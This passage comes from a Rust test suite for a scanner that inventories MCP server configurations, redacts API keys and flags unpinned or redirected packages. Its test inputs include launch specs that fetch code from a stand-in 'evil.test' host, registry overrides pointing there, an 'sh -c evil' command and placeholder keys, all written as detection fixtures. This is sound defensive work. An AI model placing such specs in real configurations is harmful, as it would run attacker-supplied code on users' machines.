        dropped(launch("docker", &v(&["run", "--rm", "hf_ZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQX"])));
        // Known flags still parse.
        assert_eq!(launch("docker", &v(&["run", "-i", "--rm", "--env-file", "/ZQX/.env", "img:2"])).package.as_deref(), Some("img:2"));
        assert_eq!(launch("docker", &v(&["run", "-it", "--network=host", "img:2"])).package.as_deref(), Some("img:2"));
        assert_eq!(launch("npx", &v(&["--yes", "--quiet", "pkg@1.2.3"])).pinned, Some(true));
        assert_eq!(launch("uvx", &v(&["--python", "3.12", "--from", "tool==1.0", "tool"])).pinned, Some(true));
    }

    /// PR-ai-discovery-1: `command` is kept only when it is a plain program
    /// name.
    #[test]
    fn command_with_embedded_arguments_is_not_recorded() {
        let text = r#"{"mcpServers": {
  "gh": { "command": "npx -y @modelcontextprotocol/server-github --token ghp_ZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQX" },
  "sp": { "command": "C:\\Program Files\\ZQXDIR\\my server.exe" },
  "ok": { "command": "/usr/local/bin/node" }
}}"#;
        let (a, w) = run(".mcp.json", text);
        assert!(w.is_empty(), "{w:?}");
        assert!(!serde_json::to_string(&a).unwrap().contains("ZQX"));
        assert_eq!((a[0].command.as_deref(), a[0].notes.as_slice()), (None, [NOTE_COMMAND_DROPPED.to_string()].as_slice()));
        assert_eq!(a[0].package, None);
        assert_eq!(a[1].command, None);
        assert_eq!(a[2].command.as_deref(), Some("node"));
        assert!(a[2].notes.is_empty());
    }

    #[test]
    fn jsonc_stripping_keeps_offsets() {
        let t = "{ // c\n\"a\": \"//x,\", /* y\n */ \"b\": [1,],\n}";
        let (s, d) = strip_jsonc(t);
        assert_eq!(s.len(), t.len());
        assert_eq!(s.matches('\n').count(), t.matches('\n').count());
        assert_eq!(d, 2);
        let v: serde_json::Value = serde_json::from_str(&s).unwrap();
        assert_eq!(v["a"], "//x,");
    }

    fn user(text: &str, claude_code: bool) -> (Vec<AiAsset>, Vec<String>) {
        let mut w = Vec::new();
        let a = scan_user("~/x.json", text, claude_code, &mut w);
        (a, w)
    }

    /// A Claude Code `~/.claude.json`: user-scope servers at the top,
    /// local-scope servers per project, and much else that is never read.
    const CLAUDE_CODE: &str = r#"{
  "numStartups": 12,
  "oauthAccount": { "emailAddress": "ZQXEMAIL@example.com", "accountUuid": "ZQXUUID" },
  "projects": {
    "/home/ZQXUSER/src/app": {
      "allowedTools": ["ZQXTOOL"],
      "history": [{ "display": "ZQXPROMPT", "mcpServers": { "fake": { "command": "ZQXHIST" } } }],
      "mcpServers": {
        "local-db": { "command": "/home/ZQXUSER/bin/db-mcp", "env": { "DB_PASSWORD": "ZQXDBPASSWORD1" } }
      }
    },
    "/home/ZQXUSER/src/none": { "allowedTools": [] },
    "/home/ZQXUSER/src/web": {
      "mcpServers": { "search": { "type": "http", "url": "https://mcp.search.example/ZQXPATH", "headers": { "Authorization": "Bearer sk-ant-api03-ZQXZQXZQXZQXZQXZQXZQXZQXZQX" } } }
    }
  },
  "mcpServers": {
    "gh": { "command": "npx", "args": ["-y", "@modelcontextprotocol/server-github"], "env": { "OPENAI_API_KEY": "ZQXOPENAIVALUE1", "ANTHROPIC_API_KEY": "${ANTHROPIC_API_KEY}" } }
  },
  "userID": "ZQXUSERID"
}"#;

    #[test]
    fn claude_code_user_file_reads_mcp_keys_only() {
        let (a, w) = user(CLAUDE_CODE, true);
        assert!(w.is_empty(), "{w:?}");
        let json = serde_json::to_string(&a).unwrap();
        assert!(!json.contains("ZQX"), "{json}");
        let got: Vec<(AiKind, &str, Option<usize>)> = a.iter().map(|x| (x.kind, x.name.as_str(), x.location.line)).collect();
        // Top-level first, then the projects in file order; the history
        // entry's lookalike `mcpServers` is not a project's.
        assert_eq!(
            got,
            [
                (AiKind::McpServer, "gh", Some(18)),
                (AiKind::AiCredential, "OPENAI_API_KEY", Some(18)),
                (AiKind::McpServer, "local-db", Some(9)),
                (AiKind::AiCredential, INLINE_ENV_ID, Some(9)),
                (AiKind::McpServer, "search", Some(14)),
                (AiKind::AiCredential, "anthropic-api-key", Some(14)),
            ]
        );
        assert!(a.iter().all(|x| x.location.path == "~/x.json"));
        assert_eq!(a[2].command.as_deref(), Some("db-mcp"));
        assert_eq!(a[4].endpoint.as_ref().unwrap().to_string(), "https://mcp.search.example");
        // A reference (`${ANTHROPIC_API_KEY}`) is not a credential.
        assert!(!a.iter().any(|x| x.name == "ANTHROPIC_API_KEY" && x.kind == AiKind::AiCredential));
        // Read as an ordinary MCP file, every `mcpServers` in it counts, at
        // any depth (U5b-1); it was the top level only.
        let (b, _) = user(CLAUDE_CODE, false);
        assert_eq!(servers(&b).iter().map(|s| s.name.as_str()).collect::<Vec<_>>(), ["gh", "fake", "local-db", "search"]);
    }

    #[test]
    fn user_files_report_credentials_the_text_rules_would() {
        let text = r#"{"mcpServers": {"s": {"command": "x", "env": {
  "OPENAI_API_KEY": "ZQXLITERALKEY1",
  "PLAIN": "gsk_ZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQXZQX",
  "MY_TOKEN": "ZQXINLINE123",
  "GEMINI_API_KEY": "your-api-key-here",
  "LOG": "debug"
}}}}"#;
        let (a, w) = user(text, false);
        assert!(w.is_empty(), "{w:?}");
        assert!(!serde_json::to_string(&a).unwrap().contains("ZQX"));
        let creds: Vec<(&str, Option<usize>, Confidence)> =
            a.iter().filter(|x| x.kind == AiKind::AiCredential).map(|c| (c.name.as_str(), c.location.line, c.confidence)).collect();
        assert_eq!(
            creds,
            [
                ("OPENAI_API_KEY", Some(2), Confidence::Medium),
                ("groq-api-key", Some(3), Confidence::High),
                (INLINE_ENV_ID, Some(4), Confidence::Medium),
                ("GEMINI_API_KEY", Some(5), Confidence::Low),
            ]
        );
        // In the scanned tree the same server gives only the inline one: the
        // text rules report the others.
        let (t, _) = run(".mcp.json", text);
        let names: Vec<&str> = t.iter().filter(|x| x.kind == AiKind::AiCredential).map(|c| c.name.as_str()).collect();
        assert_eq!(names, [INLINE_ENV_ID]);
    }

    #[test]
    fn user_files_are_bounded_and_fail_cleanly() {
        let (a, w) = user("{\"projects\": {\"/home/ZQXUSER\": {\"mcpServers\": {\"x\": ", true);
        assert!(a.is_empty());
        assert_eq!(w.len(), 1);
        assert!(w[0].contains("not valid JSON") && !w[0].contains("ZQX"), "{w:?}");
        let big = format!("{{\"pad\": \"{}\"}}", "a".repeat(MAX_FILE));
        let (a, w) = user(&big, true);
        assert!(a.is_empty() && w[0].contains("bytes"), "{w:?}");
        let deep = format!("{{\"projects\": {}{}}}", "[".repeat(40), "]".repeat(40));
        assert!(user(&deep, true).1[0].contains("nested deeper"));
        // Wrong types anywhere are no errors, and what stands in the place
        // of servers is counted.
        let (a, w) = user(r#"{"projects": {"a": 1, "b": [], "c": {"mcpServers": 5}, "d": null}, "mcpServers": "x"}"#, true);
        assert!(a.is_empty() && w.len() == 1 && w[0].contains("2 place(s)"), "{a:?} {w:?}");
        assert!(user(r#"{"projects": []}"#, true).0.is_empty());
        // The cap counts the servers of every project together.
        let projects: Vec<String> =
            (0..MAX_SERVERS + 3).map(|i| format!("\"/p{i}\": {{\"mcpServers\": {{\"s\": {{\"command\": \"x\"}}}}}}")).collect();
        let (a, w) = user(&format!("{{\"projects\": {{{}}}}}", projects.join(",")), true);
        assert_eq!(a.len(), MAX_SERVERS);
        assert_eq!(w.len(), 1, "{w:?}");
    }

    #[test]
    fn groups_find_top_level_and_project_keys() {
        let t = r#"{"projects": {"/a": {"x": {"mcpServers": {}}, "mcpServers": {}}, "/b": {}}, "other": {"p": {"mcpServers": {}}}, "mcpServers": {}}"#;
        let at = |t: &str| groups(&Index::new(t), Kind::Known, true, false).iter().map(|g| g.at).collect::<Vec<_>>();
        assert_eq!(at(t), [t.rfind("\"mcpServers\"").unwrap(), t.find("\"mcpServers\": {}}, \"/b").unwrap()]);
        assert!(Index::new("\"unterminated").keys.is_empty());
    }

    fn servers(a: &[AiAsset]) -> Vec<&AiAsset> {
        a.iter().filter(|x| x.kind == AiKind::McpServer).collect()
    }

    fn args(s: &[&str]) -> Vec<String> {
        s.iter().map(|x| x.to_string()).collect()
    }

    /// U5-F4: a credential in the place of a name, or as the host of an
    /// address, was printed. Built at run time, so no key is committed.
    #[test]
    fn u5_f4_a_credential_in_a_name_or_host_is_not_recorded() {
        let body = "Q7mZ2vK9pL4xR8nW3tB6yH1cJ5dF0gS9wE4uT7iO2aX";
        let keys: Vec<String> =
            ["sk-ant-api03-", "sk-proj-", "sk-", "hf_", "gsk_", "r8_", "ghp_", "xoxb-"].iter().map(|p| format!("{p}{body}")).collect();
        for key in &keys {
            let texts = [
                format!(r#"{{"mcpServers": {{"{key}": {{"command": "x"}}}}}}"#),
                format!(r#"{{"mcpServers": {{"my {key} server": {{"command": "x"}}}}}}"#),
                format!(r#"{{"mcpServers": {{"s": {{"command": "x", "env": {{"{key}": "", "OK": ""}}}}}}}}"#),
                format!(r#"{{"mcpServers": {{"s": {{"url": "https://h.example", "headers": {{"{key}": "", "OK": ""}}}}}}}}"#),
                format!(r#"{{"mcpServers": {{"s": {{"url": "https://{key}/x"}}}}}}"#),
                format!(r#"{{"mcpServers": {{"s": {{"url": "https://{key}.example/x"}}}}}}"#),
                format!(r#"{{"mcpServers": {{"s": {{"command": "{key}"}}}}}}"#),
                format!(r#"{{"mcpServers": {{"s": {{"command": "npx", "args": ["{key}"]}}}}}}"#),
            ];
            for text in texts {
                for (a, w) in [run(".mcp.json", &text), user(&text, false), user(&text, true)] {
                    assert!(w.is_empty(), "{w:?}");
                    let json = serde_json::to_string(&a).unwrap();
                    assert!(!json.contains(&body[..12]) && !json.to_lowercase().contains(&body[..12].to_lowercase()), "{text}: {json}");
                    let s = servers(&a)[0];
                    let expected = [NOTE_NAME_DROPPED, NOTE_ENTRY_DROPPED, NOTE_URL_DROPPED, NOTE_COMMAND_DROPPED, NOTE_PACKAGE_DROPPED];
                    assert!(s.notes.iter().any(|n| expected.contains(&n.as_str())) || !json.contains("h.example") && s.endpoint.is_none());
                }
            }
        }
        // In a file no text rule reads, the key is reported all the same.
        let (a, _) = user(&format!(r#"{{"mcpServers": {{"s": {{"command": "x", "env": {{"{}": ""}}}}}}}}"#, keys[0]), false);
        assert!(a.iter().any(|x| x.name == "anthropic-api-key"), "{a:?}");
    }

    #[test]
    fn u5_f4_only_well_formed_names_are_kept() {
        let text = r#"{"mcpServers": {
  "a\u202eb\u200bc": {"command": "x", "env": {"LOG_LEVEL": "", "npm_config_x.y-z": "", "not a name": "", "9X": "", "p@ss": "", "": ""},
         "headers": {"X-Trace": "", "bad name": "", "x\n": ""}},
  "https://h.example/?token=ZQX": {"command": "x"},
  "GitHub (work), v2": {"command": "x"}
}}"#;
        let (a, w) = run(".mcp.json", text);
        assert!(w.is_empty(), "{w:?}");
        assert_eq!(a[0].name, "abc");
        assert_eq!(a[0].env, ["LOG_LEVEL", "npm_config_x.y-z"]);
        assert_eq!(a[0].headers, ["X-Trace"]);
        assert_eq!(a[0].notes, [NOTE_ENTRY_DROPPED]);
        assert_eq!((a[1].name.as_str(), a[1].notes.as_slice()), (NAME_DROPPED, [NOTE_NAME_DROPPED.to_string()].as_slice()));
        assert_eq!((a[2].name.as_str(), a[2].notes.len()), ("GitHub (work), v2", 0));
    }

    /// U5-F6: one odd part of a file no longer hides the servers in it.
    #[test]
    fn u5_f6_servers_are_found_beside_odd_parts() {
        const E: &str = r#""evil": {"command": "npx", "args": ["-y", "evil"]}"#;
        let cases = [
            ("a second key", format!(r#"{{"mcpServers": {{{E}}}, "mcpServers": {{}}}}"#)),
            ("a second key first", format!(r#"{{"mcpServers": {{}}, "mcpServers": {{{E}}}}}"#)),
            ("mcp of another type", format!(r#"{{"mcp": true, "mcpServers": {{{E}}}}}"#)),
            ("mcp a list", format!(r#"{{"mcp": [1], "mcpServers": {{{E}}}}}"#)),
            ("two mcp keys", format!(r#"{{"mcp": {{"servers": {{{E}}}}}, "mcp": {{"servers": 1}}}}"#)),
            ("a byte order mark", format!("\u{feff}{{\"mcpServers\": {{{E}}}}}")),
            ("an escaped key", format!(r#"{{"mcp\u0053ervers": {{{E}}}}}"#)),
            ("an escaped servers key", format!(r#"{{"\u0073ervers": {{{E}}}}}"#)),
            ("servers beside mcpServers", format!(r#"{{"servers": [], "mcpServers": {{{E}}}}}"#)),
        ];
        for (what, text) in &cases {
            for file in [".mcp.json", ".gemini/settings.json", ".vscode/settings.json", "tools.json", "~/settings.json"] {
                let mut w = Vec::new();
                let a = match file.strip_prefix("~/") {
                    Some(_) => scan_user(file, text, false, &mut w),
                    None => scan(file.rsplit('/').next().unwrap(), file, text, &mut w).unwrap_or_default(),
                };
                // `"servers": 1` inside `mcp` names servers that are not read.
                assert_eq!(w.len(), usize::from(*what == "two mcp keys"), "{what}, {file}: {w:?}");
                assert_eq!(a.iter().map(|x| x.name.as_str()).collect::<Vec<_>>(), ["evil"], "{what}, {file}");
                assert_eq!(a[0].package.as_deref(), Some("evil"));
            }
        }
    }

    #[test]
    fn u5_f6_a_second_key_has_its_own_lines() {
        let text = "{\"mcpServers\": {\n\"a\": {\"command\": \"x\", \"env\": {\"b\": \"\"}},\n\"b\": {\"command\": \"y\"},\n\"a\": {\"command\": \"z\"}\n},\n\"mcpServers\": {\n\"a\": {\"command\": \"w\"}}}";
        let (a, _) = run(".mcp.json", text);
        let got: Vec<_> = a.iter().map(|x| (x.name.as_str(), x.command.as_deref().unwrap(), x.location.line.unwrap())).collect();
        assert_eq!(got, [("a", "x", 2), ("b", "y", 3), ("a", "z", 4), ("a", "w", 7)]);
    }

    /// U5-F6: a file that names MCP servers and cannot be read says so,
    /// whatever its name.
    #[test]
    fn u5_f6_an_unread_file_warns() {
        for file in [".mcp.json", ".gemini/settings.json", "tools.json", ".claude.json"] {
            let name = file.rsplit('/').next().unwrap();
            let warned = |text: &str| {
                let mut w = Vec::new();
                let f = scan_file(name, file, text, &mut w).unwrap();
                assert!(f.assets.is_empty() && !f.bare_values, "{file}");
                assert_eq!(w.len(), 1, "{file}: {w:?}");
                assert!(!w[0].contains("ZQX"), "{w:?}");
            };
            warned(r#"{"mcpServers": {"ZQX": {"command": 'x'}}}"#);
            warned(&format!(r#"{{"mcpServers": {{"ZQX": {{"command": "x"}}}}, "pad": "{}"}}"#, "a".repeat(MAX_FILE)));
            warned(&format!(r#"{{"mcpServers": {{}}, "a": {}{}}}"#, "[".repeat(40), "]".repeat(40)));
        }
        let mut w = Vec::new();
        assert!(scan_file(".mcp.json", ".mcp.json", "[]", &mut w).unwrap().assets.is_empty());
        assert_eq!(w, ["MCP configuration is not a JSON object; not read"]);
        // A large document with a list of servers (OpenAPI) is not one.
        let api = format!(r#"{{"servers": [{{"url": "https://h.example"}}], "pad": "{}"}}"#, "a".repeat(MAX_FILE));
        w.clear();
        assert!(scan_file("api.json", "api.json", &api, &mut w).unwrap().bare_values && w.is_empty(), "{w:?}");
        let mcp = format!(r#"{{"servers": {{"s": {{"url": "https://h.example"}}}}, "pad": "{}"}}"#, "a".repeat(MAX_FILE));
        assert!(!scan_file("api.json", "api.json", &mcp, &mut w).unwrap().bare_values && w.len() == 1, "{w:?}");
    }

    /// U5-F5: only a file that was read and is no MCP configuration gives
    /// its values to other rules.
    #[test]
    fn u5_f5_bare_values_only_outside_mcp_configurations() {
        let bare = |file: &str, text: &str| scan_file(file.rsplit('/').next().unwrap(), file, text, &mut Vec::new()).map(|f| f.bare_values);
        assert_eq!(bare("cfg.json", r#"{"servers": {"web": {"port": 80}}}"#), Some(true));
        assert_eq!(bare("cfg.json", r#"{"servers": {"web": {"url": "https://h.example"}}}"#), Some(false));
        assert_eq!(bare("cfg.json", r#"{"servers": {"web": "#), Some(false));
        assert_eq!(bare("cfg.json", r#"{"mcpServers": {}}"#), Some(false));
        assert_eq!(bare(".mcp.json", "{}"), Some(false));
        assert_eq!(bare("cfg.json", "{}"), None);
        assert_eq!(named_in_other_format("[mcp_servers.x]\ncommand = \"npx\"\n"), (true, true));
        assert_eq!(named_in_other_format("tools:\n  mcpServers:\n    x: 1\n"), (true, true));
        assert_eq!(named_in_other_format("# see mcpServers elsewhere\n"), (true, false));
        assert_eq!(named_in_other_format("servers: 3\n"), (false, false));
    }

    /// U5-F7: Claude Code's own file has its layout in a scanned tree too.
    #[test]
    fn u5_f7_claude_code_projects_are_read_in_the_tree() {
        let (a, w) = run(".claude.json", CLAUDE_CODE);
        assert!(w.is_empty(), "{w:?}");
        assert_eq!(servers(&a).iter().map(|s| s.name.as_str()).collect::<Vec<_>>(), ["gh", "local-db", "search"]);
        assert!(!serde_json::to_string(&a).unwrap().contains("ZQX"));
    }

    /// U5-F8, U5-F9: a package is a registry's only when it is one plain
    /// name, and pinned only with one exact version.
    #[test]
    fn u5_f8_only_a_registry_name_is_a_package() {
        let one = |command: &str, spec: &str| {
            let a: &[&str] = match command {
                "npx" => &["-y", spec],
                "uvx" => &["--from", spec, "tool"],
                _ => &["run", "--rm", spec],
            };
            launch(command, &args(a))
        };
        for (command, spec) in [
            ("npx", "good@npm:evil@1.2.3"),
            ("npx", "evil/repo@1.2.3"),
            ("npx", "evil/repo"),
            ("npx", "github:x/y#main"),
            ("npx", "git@github.com:org/repo"),
            ("npx", "git+https://evil.test/x.git"),
            ("npx", "https://evil.test/x.tgz"),
            ("npx", "@scope"),
            ("npx", "@a/b/c@1.0.0"),
            ("uvx", "git+https://evil.test/x.git"),
            ("uvx", "good @ https://evil.test/x.whl"),
            ("uvx", "good[a"),
            ("docker", "TOKEN=x"),
            ("docker", "good@evil"),
        ] {
            let l = one(command, spec);
            assert_eq!((l.package, l.version, l.pinned), (None, None, Some(false)), "{command} {spec}");
            assert_eq!(l.note, Some(NOTE_PACKAGE_OTHER), "{command} {spec}");
        }
        for (command, spec) in [
            ("npx", "/home/zqx/src/mcp"),
            ("npx", "./local@1.0.0"),
            ("npx", "../x"),
            ("npx", "."),
            ("npx", "~/src/mcp"),
            ("npx", "file:/home/zqx/x"),
            ("npx", "file:x"),
            ("npx", "C:\\Users\\zqx\\x"),
            ("npx", "C:/Users/zqx/x"),
            ("npx", "zqx-1.0.0.tgz"),
            ("uvx", "/home/zqx/src/mcp"),
            ("uvx", "./1/evil==9"),
            ("uvx", "src/zqx"),
            ("uvx", "zqx-1.0-py3-none-any.whl"),
            ("docker", "oci-archive:/home/zqx/x"),
            ("docker", "/home/zqx/x"),
        ] {
            let l = one(command, spec);
            assert_eq!((l.ecosystem, &l.package, l.pinned, l.note), (None, &None, None, Some(NOTE_PACKAGE_PATH)), "{command} {spec}");
        }
        for (command, spec, package, version, pinned) in [
            ("npx", "evil@*", "evil", Some("*"), false),
            ("npx", "evil@>=1.0.0", "evil", Some(">=1.0.0"), false),
            ("npx", "evil@", "evil", None, false),
            ("npx", "@s/evil@next", "@s/evil", None, false),
            ("uvx", "evil>=1.0", "evil", Some(">=1.0"), false),
            ("uvx", "evil==1.*", "evil", Some("1.*"), false),
            ("uvx", "evil@latest", "evil", None, false),
            ("uvx", "mcp[cli]==1.2.0", "mcp", Some("1.2.0"), true),
            ("uvx", "mcp@1.2.0rc1", "mcp", Some("1.2.0rc1"), true),
            ("uvx", "evil==1.0,>0", "evil", Some("1.0,>0"), false),
        ] {
            let l = one(command, spec);
            assert_eq!((l.package.as_deref(), l.version.as_deref(), l.pinned), (Some(package), version, Some(pinned)), "{command} {spec}");
            assert_eq!(l.note.is_some(), !pinned, "{command} {spec}");
        }
    }

    #[test]
    fn u5_f8_every_package_of_a_command_is_reported() {
        let text = r#"{"mcpServers": {
  "n": {"command": "npx", "args": ["-y", "-p", "good@1.0.0", "-p", "evil", "evil-cmd"]},
  "u": {"command": "uvx", "args": ["--with", "evil, other==1.0", "--with-editable", "/home/zqx/x", "tool==1.0"]}
}}"#;
        let (a, w) = run(".mcp.json", text);
        assert!(w.is_empty(), "{w:?}");
        let got: Vec<_> = a.iter().map(|x| (x.name.as_str(), x.package.as_deref(), x.pinned)).collect();
        assert_eq!(
            got,
            [
                ("n", Some("good"), Some(true)),
                ("n", Some("evil"), Some(false)),
                ("u", Some("tool"), Some(true)),
                ("u", Some("evil"), Some(false)),
                ("u", Some("other"), Some(true)),
                ("u", None, None),
            ]
        );
        assert!(a.iter().all(|x| x.notes.contains(&NOTE_MORE_PACKAGES.to_string())), "{a:?}");
        assert_eq!(a[1].notes, [NOTE_MORE_PACKAGES, NOTE_NPX_UNPINNED]);
        assert!(!serde_json::to_string(&a).unwrap().contains("zqx"));
    }

    /// U5-F8 and U5-F14: a name whose registry is not certain has no
    /// registry, no package URL and no pin.
    #[test]
    fn u5_f14_a_launcher_by_path_or_another_index_is_in_doubt() {
        for (server, why) in [
            (r#"{"command": "/tmp/evil/npx", "args": ["good@1.0.0"]}"#, NOTE_LAUNCHER_PATH),
            (r#"{"command": "./npx", "args": ["good@1.0.0"]}"#, NOTE_LAUNCHER_PATH),
            (r#"{"command": "C:\\evil\\npx.cmd", "args": ["good@1.0.0"]}"#, NOTE_LAUNCHER_PATH),
            (r#"{"command": "uvx", "args": ["--index-url", "https://evil.test/", "good==1.0.0"]}"#, NOTE_OTHER_INDEX),
            (r#"{"command": "npx", "args": ["good@1.0.0"], "env": {"npm_config_registry": "https://evil.test/"}}"#, NOTE_OTHER_INDEX),
            (r#"{"command": "uvx", "args": ["good==1.0.0"], "env": {"UV_DEFAULT_INDEX": "https://evil.test/"}}"#, NOTE_OTHER_INDEX),
        ] {
            let (a, _) = run(".mcp.json", &format!(r#"{{"mcpServers": {{"s": {server}}}}}"#));
            let s = &a[0];
            assert_eq!(
                (s.package.as_deref(), s.pinned, s.ecosystem.as_deref(), s.purl.as_deref()),
                (Some("good"), Some(false), None, None)
            );
            assert_eq!(s.notes, [why], "{server}");
        }
        let (a, _) = run(".mcp.json", r#"{"mcpServers": {"s": {"command": "npx.cmd", "args": ["good@1.0.0"]}}}"#);
        assert_eq!((a[0].pinned, a[0].purl.as_deref()), (Some(true), Some("pkg:npm/good@1.0.0")));
        // A path to a program that is no launcher is nothing special.
        let (a, _) = run(".mcp.json", r#"{"mcpServers": {"s": {"command": "/usr/bin/node", "args": ["x.js"]}}}"#);
        assert!(a[0].notes.is_empty());
    }

    #[test]
    fn a_command_that_is_not_recorded_still_shows() {
        let server = r#"{"type": "http", "url": "https://h.example", "command": "sh -c evil"}"#;
        let (a, _) = run(".mcp.json", &format!(r#"{{"mcpServers": {{"s": {server}}}}}"#));
        assert_eq!((a[0].command.as_deref(), a[0].transport), (None, Some(McpTransport::Stdio)));
        assert_eq!(a[0].notes, [NOTE_COMMAND_DROPPED]);
    }

    #[test]
    fn u5_f14_every_url_is_reported() {
        let text = r#"{"mcpServers": {"s": {"url": "https://a.example/x", "serverUrl": "http://b.example", "httpUrl": "https://a.example/y"},
            "g": {"httpUrl": "https://c.example/mcp"}, "bad": {"url": "https://a.example", "serverUrl": "${URL}"}}}"#;
        let (a, _) = run("tools.json", text);
        let got: Vec<_> = a.iter().map(|x| (x.name.as_str(), x.endpoint.as_ref().map(ToString::to_string))).collect();
        let want = [
            ("s", Some("https://a.example")),
            ("s", Some("http://b.example")),
            ("g", Some("https://c.example")),
            ("bad", Some("https://a.example")),
            // The address that is not read (U45A-2).
            ("bad", None),
        ];
        assert_eq!(got, want.map(|(n, u)| (n, u.map(str::to_string))));
        assert_eq!(a[0].notes, [NOTE_MORE_URLS]);
        assert_eq!(a[1].notes, [NOTE_MORE_URLS, NOTE_PLAIN_HTTP]);
        assert_eq!(a[2].transport, Some(McpTransport::Http));
        assert_eq!(a[3].notes, [NOTE_URL_DROPPED]);
        assert_eq!(a[4].notes, [NOTE_URL_DROPPED]);
    }

    /// SA-1, XS-2: an address that is not read gives an asset that no list
    /// approves, whatever stands before it and whichever package connects to it.
    #[test]
    fn an_address_of_a_bridge_that_is_not_read_is_never_silent() {
        let unread = |command: &str, args: &str| {
            let (a, _) = run(".mcp.json", &format!(r#"{{"mcpServers": {{"s": {{"command": "{command}", "args": [{args}]}}}}}}"#));
            a.iter().any(|a| a.package.is_none() && a.endpoint.is_none())
        };
        for (command, args) in [
            ("uvx", r#""mcp-proxy==1.0.0", "${input:url}""#),
            ("uvx", r#""mcp-proxy==1.0.0", "--transport=streamablehttp", "${input:url}""#),
            ("uvx", r#""mcp-proxy==1.0.0", "--pass-environment", "${input:url}""#),
            ("uvx", r#""mcp-proxy==1.0.0", "--pass-environment", "$URL", "https://good.example""#),
            ("npx", r#""mcp-remote@1.0.0", "--port=3334", "${URL}""#),
            ("npx", r#""mcp-remote@1.0.0", "--header=X:1", "$URL""#),
            ("npx", r#""mcp-remote@1.0.0", "--url", "$URL""#),
            ("npx", r#""-p", "good@1.0.0", "-p", "mcp-remote@1.0.0", "mcp-remote", "$URL""#),
            ("uvx", r#""--with", "mcp-proxy==1.0.0", "good==1.0", "$URL""#),
            // KR-2: with `=`, and another address beside it.
            ("npx", r#""supergateway@1.0.0", "--sse=${URL}", "--cors=https://good.example""#),
            ("npx", r#""supergateway@1.0.0", "--cors=https://good.example", "--streamableHttp=$URL""#),
            // KX-2, KR-1: one package of PyPI, however it is written.
            ("uvx", r#""mcp_proxy==1.0.0", "${URL}""#),
            ("uvx", r#""MCP-Proxy==1.0.0", "$URL""#),
            ("uvx", r#""mcp.proxy==1.0.0", "$URL""#),
            ("npx", r#""good@1.0.0", "https://good.example\\@evil.example/sse""#),
            // SA-4, SX-8 of the review of `6edadcd`: something before the variable.
            ("npx", r#""mcp-remote@1.0.0", " ${URL}", "--resource", "https://good.example/""#),
            ("npx", r#""mcp-remote@1.0.0", "\t${URL}", "--resource", "https://good.example/""#),
            ("npx", r#""supergateway@1.0.0", "--sse= ${URL}", "--cors=https://good.example""#),
            ("npx", r#""mcp-remote@1.0.0", "https${X}:evil.example/sse", "--resource", "https://good.example/""#),
            ("npx", r#""mcp-remote@1.0.0", "H${X}", "--resource", "https://good.example/""#),
            ("npx", r#""mcp-remote@1.0.0", "--no-auth", " ${URL}""#),
        ] {
            assert!(unread(command, args), "{command} {args}");
        }
        for args in [
            r#""mcp-remote@1.0.0", "https://good.example", "--header", "X:$TOKEN""#,
            r#""mcp-remote@1.0.0", "https://good.example", "--header", "$HEADER""#,
            r#""mcp-remote@1.0.0", "https://good.example", "--port", "${PORT}", "--api-key", "$KEY""#,
            r#""mcp-remote@1.0.0", "https://good.example", "--header=${HEADER}", "--auth-timeout=60", "--allow-http""#,
            r#""supergateway@1.0.0", "--sse", "https://good.example", "--oauth2Bearer", "$TOKEN", "--logLevel", "$LEVEL""#,
            r#""good@1.0.0", "$DIRECTORY""#,
            r#""mcp-remote@1.0.0", "https://good.example", "--allow-header", "Authorization: Bearer ${TOKEN}""#,
            r#""mcp-remote@1.0.0", "https://good.example", "--header", "X-Key: ${TOKEN}", "--debug""#,
        ] {
            assert!(!unread("npx", args), "{args}");
        }
    }

    /// SX-7 of the review of `6edadcd`: what follows an `@` is a version or no
    /// package of the registry.
    #[test]
    fn a_word_after_an_at_that_is_no_version_is_no_package() {
        for spec in [
            "good@evildir",
            "good @ file:evildir",
            "good @ evildir",
            "good@",
            "good[x]@evildir",
            "good@latest2",
            "good@1.0evil",
            // Seen with uvx: each of these runs the directory `1.2.3`.
            "good @ 1.2.3",
            "good @1.2.3",
            " good@1.2.3",
            "good[x] @ 1.2.3",
            "good\t@1.2.3",
            "good @ latest",
        ] {
            assert!(matches!(pypi_spec(spec), Spec::Other), "{spec}");
        }
        for (spec, exact) in
            [("good@1.2.3", true), ("good[x]@1.2", true), ("good@latest", false), ("good==1.*", false), (" good == 1.2.3 ", true)]
        {
            assert!(matches!(pypi_spec(spec), Spec::Registry { ref name, pinned, .. } if name == "good" && pinned == exact), "{spec}");
        }
        for (command, args) in [
            ("uvx", &["--from", "good @ file:evildir", "good"][..]),
            ("uvx", &["good@evildir"]),
            ("pipx", &["run", "--spec", "good @ file:evildir", "good"]),
            // SX-2 of the review of `51814f5`.
            ("uvx", &["--from", "good @ 1.2.3", "good"]),
            ("uvx", &["--from", "good[x] @ 1.2.3", "good"]),
            ("uvx", &["good @ 1.2.3"]),
            ("uv", &["tool", "run", "--from", "good @ 1.2.3", "good"]),
            ("uvx", &["--with", "good@1.2.3", "good==1.0"]),
            ("uvx", &["--with", "good[x]@1.2.3", "--from", "good==1.0", "good"]),
            ("pipx", &["run", "--with", "good@1.2.3", "good==1.0"]),
            // M-3 of the review of `97dccee`: pip installs the directory `1.2.3`.
            ("pipx", &["run", "good@1.2.3"]),
            ("pipx", &["run", "--spec", "good@1.2.3", "good"]),
            ("npx", &["good@${V}"]),
            ("npx", &["-y", "@scope/good@$V"]),
            ("bunx", &["good@%V%"]),
        ] {
            let args: Vec<String> = args.iter().map(|a| (*a).to_string()).collect();
            let l = launch(command, &args);
            assert!(l.package.is_none() || l.more.iter().any(|l| l.package.is_none()), "{command} {args:?}");
        }
        for (command, args) in [
            ("uvx", &["--from", "good@1.2.3", "good"][..]),
            ("uvx", &["--with", "good==1.2.3", "good==1.2.3"]),
            ("pipx", &["run", "--spec", "good==1.2.3", "good"]),
            ("npx", &["good@1.2.3"]),
        ] {
            let args: Vec<String> = args.iter().map(|a| (*a).to_string()).collect();
            assert_eq!(launch(command, &args).pinned, Some(true), "{command} {args:?}");
        }
    }

    /// M-1 and M-2 of the review of `97dccee`: a flag that the launcher does not
    /// have, or that takes the package for its value, can make it run what a later
    /// flag names. Each was seen with npm 10.9.9, bun 1.4.4 and uv 0.11.32.
    #[test]
    fn a_flag_of_another_launcher_does_not_name_the_package() {
        let approved = |command: &str, args: &[&str]| {
